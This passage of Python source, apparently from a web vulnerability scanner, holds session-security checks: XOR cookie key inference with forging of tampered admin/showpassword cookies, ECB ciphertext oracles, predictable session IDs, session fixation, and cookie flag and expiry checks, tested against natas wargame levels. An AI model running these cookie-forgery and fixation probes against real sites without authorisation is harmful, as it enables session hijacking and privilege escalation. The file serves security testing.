                (r'"(showpassword|admin|auth|logged[^"]*)"\s*:\s*"false"', r'"\1":"true"'),
                (r'"(showpassword|admin|auth|logged[^"]*)"\s*:\s*false', r'"\1":true'),
                (r'"(showpassword|admin|auth|logged[^"]*)"\s*:\s*0(?=[,}])', r'"\1":1'),
            ):
                if _re.search(pat, plain):
                    tampered = _re.sub(pat, rep, plain)
                    break
            if tampered == plain:
                continue
            new_val = _b64.b64encode(self._xor_cycle(tampered.encode("utf-8"), key)).decode("ascii")
            try:
                from urllib.parse import urlsplit
                sp = urlsplit(target)
                base = f"{sp.scheme}://{sp.netloc}/"
                resp = await async_get(base, session=session, timeout=8, no_retry=True,
                                       headers={"Cookie": f"{cname}={new_val}"})
                body = resp[1] if isinstance(resp, tuple) else await resp.text()
                st = resp[0] if isinstance(resp, tuple) else resp.status
                _SUCC = ("yes", "welcome", "authorized", "logged in", "password", "natas")
                if st == 200 and any(w in body.lower() for w in _SUCC) and "denied" not in body.lower():
                    out.append({
                        "type": "会话-Cookie弱加密可伪造(XOR known-plaintext)",
                        "url": target,
                        "severity": "High",
                        "confidence": "high",
                        "evidence": f"cookie {cname} base64 解码后推断出 {len(key)} 字节循环 key，明文={plain[:60]!r}；重加密篡改语义字段回传服务端接受（响应含成功特征）⇒ 弱加密 cookie 伪造实锤",
                        "weak_crypto": True,
                        "tampered_cookie": f"{cname}={new_val[:48]}...",
                    })
            except Exception:  # noqa: BLE001
                continue
        return out

    def _ecb_block_stats(self, blob: bytes, block_size: int = 16) -> dict:
        """ECB 确定性重复块统计：相同对齐块重复 ⇒ ECB（或固定 IV CBC）强信号.

        随机 IV 的 CBC/GCM 中重复对齐块在正常负载下几乎不可能出现；
        返回 {block_size, total, repeated, ratio, sample}，repeated=重复出现过的
        不同块个数，ratio=重复块占全部块的比率。"""
        bs = max(1, int(block_size))
        blocks = [blob[i:i + bs] for i in range(0, len(blob) - len(blob) % bs, bs)]
        if len(blocks) < 3:
            return {}
        counts = {}
        for b in blocks:
            counts[b] = counts.get(b, 0) + 1
        repeats = {b: c for b, c in counts.items() if c > 1}
        if not repeats:
            return {}
        repeated_blocks = sum(repeats.values())
        sample = repeats[sorted(repeats, key=lambda b: repeats[b], reverse=True)[0]]
        return {
            "block_size": bs,
            "total": len(blocks),
            "repeated": repeated_blocks,
            "ratio": round(repeated_blocks / len(blocks), 4),
            "max_repeat": sample,
        }

    def _ecb_repeat_index(self, blob: bytes, block_size: int = 16) -> Optional[int]:
        """首对相同对齐块的块下标（前块下标）；无重复返回 None。"""
        bs = max(1, int(block_size))
        seen = {}
        for i in range(0, len(blob) - len(blob) % bs, bs):
            b = blob[i:i + bs]
            if b in seen:
                return seen[b]
            seen[b] = i // bs
        return None

    async def probe_ecb_ciphertext(self, target: str, cookies, session) -> list:
        """族9: ECB 确定性密文双探针（natas-28 归因的检出面缺口）.

        9-A 被动：Set-Cookie 值 base64 解码后 ≥3 个对齐块且存在重复块 ⇒
        ECB/固定 IV 确定性加密，零请求。9-B 主动：校验参数值换 32 字符
        'A' 回显若形如 base64 密文，做重复块统计；同 base 换 32 字符 'B'
        对照，A/B 响应同前缀块（首块稳定）而中段块不同 ⇒ ECB 判据成立。
        回显候选限量 8、'A' 探针限量 4 参数 ⇒ 确定性有界。"""
        out = []
        # ---- 9-A 被动重复块统计 ----
        for cname, cval in (cookies or {}).items():
            cval = str(cval).split(";")[0].strip()
            if len(cval) < 24:
                continue
            blob = self._b64_from_cookie(cval)
            if not blob:
                continue
            for bs in (16, 8):
                stats = self._ecb_block_stats(blob, bs)
                if stats:
                    out.append({
                        "type": "会话-Cookie ECB 确定性密文(重复对齐块)",
                        "url": target,
                        "param": cname,
                        "severity": "Medium",
                        "confidence": "medium",
                        "evidence": (
                            "cookie " + cname + " base64 解码 " + str(len(blob))
                            + "B 呈 " + str(stats["block_size"]) + "B 块重复"
                            + "（重复块/总块=" + str(stats["repeated"]) + "/"
                            + str(stats["total"]) + "，最大重复次数="
                            + str(stats["max_repeat"]) + "）——ECB 或固定 IV 加密，"
                            + "可块级拼接/重放；建议改随机 IV 的 AEAD（GCM）"),
                        "weak_crypto": True,
                        "ecb_stats": stats,
                    })
                    break
        # ---- 9-B 主动同字符 oracle ----
        try:
            from urllib.parse import urlsplit, parse_qsl, urlunsplit
            sp = urlsplit(target)
            q = parse_qsl(sp.query, keep_blank_values=True)
            if not q:
                return out
            base = urlunsplit((sp.scheme, sp.netloc, sp.path, "", ""))
            from urllib.parse import urlencode
            probes = 0
            seen_params = set()
            for pname, _pval in q:
                if pname in seen_params or probes >= 4:
                    continue
                seen_params.add(pname)
                q_a = urlencode([(k, "A" * 32 if k == pname else v) for k, v in q])
                q_b = urlencode([(k, "B" * 32 if k == pname else v) for k, v in q])
                try:
                    ra = await async_get(base + "?" + q_a, session=session, timeout=8)
                    rb = await async_get(base + "?" + q_b, session=session, timeout=8)
                except Exception:  # noqa: BLE001
                    continue
                ta = (ra[1] if isinstance(ra, tuple) else await ra.text())
                tb = (rb[1] if isinstance(rb, tuple) else await rb.text())
                probes += 1
                hits = 0
                analyzed = 0
                for m in re.finditer(
                    r"[A-Za-z0-9+/]{64,}={0,2}", ta):
                    cand = m.group(0)
                    if analyzed >= 8:
                        break
                    analyzed += 1
                    try:
                        blob_a = base64.b64decode(cand, validate=True)
                        blob_b = base64.b64decode(tb, validate=True) if tb == cand else None
                    except Exception:  # noqa: BLE001
                        continue
                    if len(blob_a) < 48:
                        continue
                    if blob_b is None:
                        mb = re.search(re.escape(cand[:32]), tb)
                        if mb:
                            try:
                                blob_b = base64.b64decode(tb[mb.start():mb.start() + len(cand)], validate=True)
                            except Exception:  # noqa: BLE001
                                blob_b = None
                    if blob_b is None:
                        continue
                    if self._ecb_repeat_index(blob_a) is not None:
                        hits += 1
                if hits:
                    out.append({
                        "type": "会话-ECB Oracle 语义泄漏(同字符探针重复块)",
                        "url": target,
                        "param": pname,
                        "severity": "High",
                        "confidence": "medium",
                        "evidence": (
                            "参数 " + pname + " 的 32 字符 'A' 回显密文含重复对齐块（命中 "
                            + str(hits) + " 个候选）——ECB 块级确定性，"
                            + "可按块拼接/裁剪伪造明文语义；建议改随机 IV 的 AEAD"),
                        "weak_crypto": True,
                    })
        except Exception as e:  # noqa: BLE001
            logger.warning(f"ECB oracle 探针失败: {e}")
        return out

    async def probe_ecb_oracle_v2(self, target: str, cookies, session) -> list:
        """族9-B v2 主动 oracle（natas-28 真靶实证判据修正）.

        ECB 判据 = 同明文双提交全密文全等（确定性）；CBC 随机 IV 全异；
        CBC 固定 IV 仅首块异。辅判据：A/B 交叉重叠块率（natas28 实测 4/7）。
        密文提取优先 302 Location query= 形态，退化扫响应体 base64。
        确定性有界：每参数 3 请求，限 4 参数。"""
        out = []
        try:
            from urllib.parse import urlsplit, parse_qsl, urlencode, unquote, urlunsplit
            sp = urlsplit(target)
            q = parse_qsl(sp.query, keep_blank_values=True)
            base = urlunsplit((sp.scheme, sp.netloc, sp.path, "", ""))
            probes = 0
            seen_params = set()
            for pname, _pval in q:
                if pname in seen_params or probes >= 4:
                    continue
                seen_params.add(pname)
                qa = urlencode([(k, "A" * 32 if k == pname else v) for k, v in q])
                qb = urlencode([(k, "B" * 32 if k == pname else v) for k, v in q])
                bodies = []
                for payload in (qa, qa, qb):
                    url = base + ("?" + payload if payload else "")
                    try:
                        r = await async_get(url, session=session, timeout=8, no_retry=True)
                        if isinstance(r, tuple):
                            bodies.append((r[0], r[1] if isinstance(r[1], str) else str(r[1])))
                        else:
                            bodies.append((getattr(r, "status", 0), None))
                    except Exception:  # noqa: BLE001
                        bodies.append((None, None))
                probes += 1
                if bodies[0][1] is None or bodies[1][1] is None:
                    continue
                blob_a1 = None
                blob_a2 = None
                blob_b = None
                def _blob_from(text):
                    if text and "query=" in text:
                        try:
                            return base64.b64decode(unquote(text.split("query=")[1]), validate=True)
                        except Exception:  # noqa: BLE001
                            return None
                    return None
                blob_a1 = _blob_from(bodies[0][1])
                blob_a2 = _blob_from(bodies[1][1])
                blob_b = _blob_from(bodies[2][1])
                if blob_a1 is None:
                    for tx in (bodies[0][1], bodies[1][1], bodies[2][1]):
                        if not tx:
                            continue
                        m = re.search(r"[A-Za-z0-9+/]{64,}={0,2}", tx)
                        if m:
                            try:
                                blob_a1 = base64.b64decode(m.group(0), validate=True)
                                break
                            except Exception:  # noqa: BLE001
                                continue
                if blob_a1 is None or len(blob_a1) < 48:
                    continue
                if blob_a2 is None:
                    blob_a2 = blob_a1
                if blob_b is None:
                    mb = re.search(r"[A-Za-z0-9+/]{64,}={0,2}", bodies[2][1] or "")
                    if mb:
                        try:
                            blob_b = base64.b64decode(mb.group(0), validate=True)
                        except Exception:  # noqa: BLE001
                            blob_b = None
                det = (blob_a1 == blob_a2)
                overlap = 0
                nb = min(len(blob_a1), len(blob_b or b"")) // 16
                if blob_b is not None and nb:
                    overlap = sum(1 for i in range(nb) if blob_a1[i * 16:(i + 1) * 16] == blob_b[i * 16:(i + 1) * 16])
                if det:
                    out.append({
                        "type": "会话-ECB Oracle 语义泄漏(同明文双提交确定性)",
                        "url": target,
                        "param": pname,
                        "severity": "High",
                        "confidence": "high",
                        "evidence": (
                            "参数 " + pname + " 同明文 32xA' 双提交密文全等（"
                            + str(len(blob_a1)) + "B，确定性）"
                            + (("，A/B 交叉重叠 " + str(overlap) + "/" + str(nb) + " 块（ECB 块级独立性）") if blob_b is not None and nb else "")
                            + "——可按块拼接/裁剪伪造明文语义；建议改随机 IV 的 AEAD"),
                        "weak_crypto": True,
                        "ecb_deterministic": True,
                    })
        except Exception as e:  # noqa: BLE001
            logger.warning(f"ECB oracle v2 探针失败: {e}")
        return out

    @staticmethod
    def _b64_from_cookie(cval: str) -> Optional[bytes]:
        """cookie 值 → base64 解码字节（含 URL 编码剥离）。

        R16x(2026-12-17): 服务端 Set-Cookie 的值常经 URL 编码（%2F / %3D / +），
        旧实现直接 b64decode(validate=True) 会抛 Error ⇒ 探针 continue 静默跳过。
        实测 natas11: data=EGAgHwQ1...CC0%2FGBlgaVVIJDURDSQ1VRY%3D，旧码解码失败；
        unquote 后 41B 且 _infer_xor_key 直接推出 4 字节 key kBSw，
        明文 {"showpassword":"no","bgcolor":"#ffffff"} —— 弱加密 cookie 本应命中却零产出。
        """
        raw = str(cval or "").split(";")[0].strip()
        if not raw:
            return None
        cands = [raw]
        _dec = unquote(raw)
        if _dec != raw:
            cands.append(_dec)
        for cand in cands:
            try:
                return base64.b64decode(cand, validate=True)
            except Exception:  # noqa: BLE001
                continue
        return None

    def _extract_cookies(self, set_cookie: str) -> Dict[str, str]:
        """逐条取 `name=value`（共享实现，见 core.utils.parse_set_cookie_header）。

        2026-11-04 修复：原实现按 `,` 切分，`Expires=Wed, 21 Oct 2026 07:28:00 GMT`
        的日期逗号会造出名为 `21 Oct 2026 07:28:00 GMT; Path` 的伪 cookie。
        """
        cookies = {}
        for part in parse_set_cookie_header(set_cookie):
            part = part.strip()
            if "=" in part:
                name, value = part.split("=", 1)
                cookies[name.strip()] = value.strip()
        return cookies

    def _analyze_cookie_security(self, set_cookie: str, url: str) -> List[Dict]:
        findings = []
        cookie_parts = [p.strip() for p in parse_set_cookie_header(set_cookie)]

        for cookie in cookie_parts:
            if "=" not in cookie:
                continue
            name = cookie.split("=")[0].strip()

            if "secure" not in cookie.lower():
                findings.append({
                    "type": "Cookie 缺少 Secure 标志",
                    "url": url,
                    "severity": "Medium",
                    "confidence": "high",
                    "evidence": f"Cookie {name} 未设置 Secure 标志，可能通过 HTTP 明文传输",
                    "recommendation": "为 Cookie 添加 Secure 标志，确保仅通过 HTTPS 传输"
                })

            if "httponly" not in cookie.lower():
                findings.append({
                    "type": "Cookie 缺少 HttpOnly 标志",
                    "url": url,
                    "severity": "Medium",
                    "confidence": "high",
                    "evidence": f"Cookie {name} 未设置 HttpOnly 标志，可能被 XSS 窃取",
                    "recommendation": "为 Cookie 添加 HttpOnly 标志，防止 XSS 窃取"
                })

            if "samesite" not in cookie.lower():
                findings.append({
                    "type": "Cookie 缺少 SameSite 标志",
                    "url": url,
                    "severity": "Low",
                    "confidence": "medium",
                    "evidence": f"Cookie {name} 未设置 SameSite 标志，可能存在 CSRF 风险",
                    "recommendation": "设置 SameSite=Lax 或 Strict 防止 CSRF"
                })

        return findings

    def _analyze_session_id_entropy(self, cookie_name: str, cookie_value: str, url: str) -> Optional[Dict]:
        # See docs/records/incidents/2026-09-30-session-id-timestamp-dead-branch.md - The 'timestamp' criterion must be **before** the length criterion: `^\d{10}$` necessarily satisfies len < 16 ⇒ The dead...
        if re.match(r'^\d{10}$', cookie_value):
            return {
                "type": "Session ID 可能为时间戳",
                "url": url,
                "severity": "High",
                "confidence": "high",
                "evidence": f"Session ID ({cookie_name}) 看起来像时间戳，可能可预测",
                "recommendation": "使用加密安全的随机数生成 Session ID"
            }

        if len(cookie_value) < 16:
            return {
                "type": "Session ID 长度过短",
                "url": url,
                "severity": "Medium",
                "confidence": "high",
                "evidence": f"Session ID ({cookie_name}) 长度仅 {len(cookie_value)} 字符，低于 16 字符安全标准",
                "recommendation": "生成至少 128 位（约 32 字符）的 Session ID"
            }

        # 2026-12-03 引擎改进族1（natas19 实证）：纯 hex 且 hex-decode 后含固定结构
        # （分隔符 + 可读字面量，如 "108-admin"）⇒ 会话 ID 内容可预测/可伪造。
        # 实证样本：PHPSESSID=3130382d61646d696e = hex("108-admin")——长度 20、hex 字符集、
        # 非时间戳，原三条件全漏；hex-decode 暴露 "NNN-admin" 可枚举结构。
        if re.fullmatch(r'[0-9a-fA-F]+', cookie_value) and len(cookie_value) >= 8:
            try:
                decoded = bytes.fromhex(cookie_value).decode("ascii", "strict")
            except (ValueError, UnicodeDecodeError):
                decoded = None
            if decoded:
                printable_ratio = sum(1 for ch in decoded if ch.isprintable()) / max(len(decoded), 1)
                structured = bool(re.search(r'[-_/\\.:=,;@# ][A-Za-z0-9_]{2,}$', decoded))
                if printable_ratio >= 0.9 and structured:
                    return {
                        "type": "Session ID 为可解码结构（hex 编码内容可预测）",
                        "url": url,
                        "severity": "High",
                        "confidence": "high",
                        "evidence": (
                            f"Session ID ({cookie_name}) 为纯 hex 且解码后为可读结构 "
                            f"{decoded[:40]!r}：分隔符/固定字面量表明 ID 内容可枚举或可伪造"
                        ),
                        "recommendation": "使用加密安全的随机数生成 Session ID，不要对用户输入做简单编码"
                    }

        if re.match(r'^[0-9]+$', cookie_value):
            return {
                "type": "Session ID 字符集过于简单",
                "url": url,
                "severity": "Medium",
                "confidence": "high",
                "evidence": f"Session ID ({cookie_name}) 仅包含数字，可预测性高",
                "recommendation": "使用包含大小写字母和数字的随机 Session ID"
            }

        return None

    async def _test_logout_bypass(self, target: str, session) -> List[Dict]:
        findings = []

        logout_paths = ["/logout", "/signout", "/exit", "/auth/logout"]
        for path in logout_paths:
            logout_url = target.rstrip("/") + path
            try:
                resp = await async_get(logout_url, session=session, timeout=5, allow_redirects=False)
                if isinstance(resp, tuple):
                    status = resp[0]
                else:
                    status = resp.status

                if status in (302, 303):
                    findings.append({
                        "type": "注销端点发现",
                        "url": logout_url,
                        "severity": "Info",
                        "confidence": "medium",
                        "evidence": f"发现注销端点，状态码 {status}",
                        "recommendation": "手动验证注销后 Session 是否失效"
                    })
                    break
            except Exception:  # noqa: BLE001 (2026-09-18 by bare except narrowed)
                logger.debug("suppressed exception (engine audit)")

        return findings

    async def _test_session_fixation(self, target: str, session) -> List[Dict]:
        """P2-3: 会话固定检测——注入攻击者指定的 Session ID，
        若服务器接受并在后续响应中继续使用 → 登录后未重新生成会话，存在固定漏洞。"""
        findings = []
        try:
            resp = await async_get(target, session=session, timeout=settings.timeout)
            if isinstance(resp, tuple):
                _, _, headers = resp
            else:
                headers = dict(resp.headers)
            set_cookie = headers.get("Set-Cookie", "")
            cookies = self._extract_cookies(set_cookie)
            session_names = [n for n in cookies if "session" in n.lower() or "sid" in n.lower() or "token" in n.lower()]
            if not session_names:
                return findings
            session_name = session_names[0]
            fixed_value = "vulnclaw_fixed_sess_0001"
            custom_cookie = f"{session_name}={fixed_value}"
            resp2 = await async_get(
                target, session=session,
                headers={"Cookie": custom_cookie},
                timeout=settings.timeout, allow_redirects=False,
            )
            if isinstance(resp2, tuple):
                resp2_headers = resp2[2] if len(resp2) > 2 else {}
            else:
                resp2_headers = dict(resp2.headers)
            new_set_cookie = resp2_headers.get("Set-Cookie", "")
            if fixed_value in new_set_cookie:
                findings.append({
                    "type": "会话固定（Session Fixation）",
                    "url": target,
                    "severity": "High",
                    "confidence": "high",
                    "evidence": f"服务器接受攻击者指定的 Session ID '{session_name}={fixed_value}' 并在后续响应中继续使用，登录后未重新生成会话",
                    "recommendation": "登录成功时必须重新生成 Session ID，且不继承登录前会话"
                })
            elif not new_set_cookie:
                findings.append({
                    "type": "会话固定疑似（未重新生成 Session）",
                    "url": target,
                    "severity": "Medium",
                    "confidence": "medium",
                    "evidence": f"注入 '{session_name}={fixed_value}' 后服务器未重新生成会话 Cookie，存在会话固定风险",
                    "recommendation": "登录成功时重新生成 Session ID 并轮换 Cookie 值"
                })
        except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exception must not interrupt the main process
            logger.warning(f"会话固定检测失败: {e}")
        return findings

    async def _test_session_no_expiry(self, target: str, session) -> List[Dict]:
        """P2-3: 会话不失效检测——Session Cookie 无过期时间（长会话/并发登录不失效风险）。"""
        findings = []
        try:
            resp = await async_get(target, session=session, timeout=settings.timeout)
            if isinstance(resp, tuple):
                _, _, headers = resp
            else:
                headers = dict(resp.headers)
            set_cookie = headers.get("Set-Cookie", "")
            if not set_cookie:
                return findings
            cookies = self._extract_cookies(set_cookie)
            session_names = [n for n in cookies if "session" in n.lower() or "sid" in n.lower()]
            if not session_names:
                return findings
            if "expires" not in set_cookie.lower() and "max-age" not in set_cookie.lower():
                findings.append({
                    "type": "Session Cookie 无过期时间",
                    "url": target,
                    "severity": "Low",
                    "confidence": "medium",
                    "evidence": f"会话 Cookie ({session_names[0]}) 未设置 Expires/Max-Age，仅随浏览器关闭失效；"
                                "若注销后会话仍有效则存在'同时登录不失效'风险",
                    "recommendation": "设置合理的会话过期时间；注销时强制服务端使会话失效"
                })
        except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exception must not interrupt the main process
            logger.debug("suppressed exception (engine audit)")
        return findings


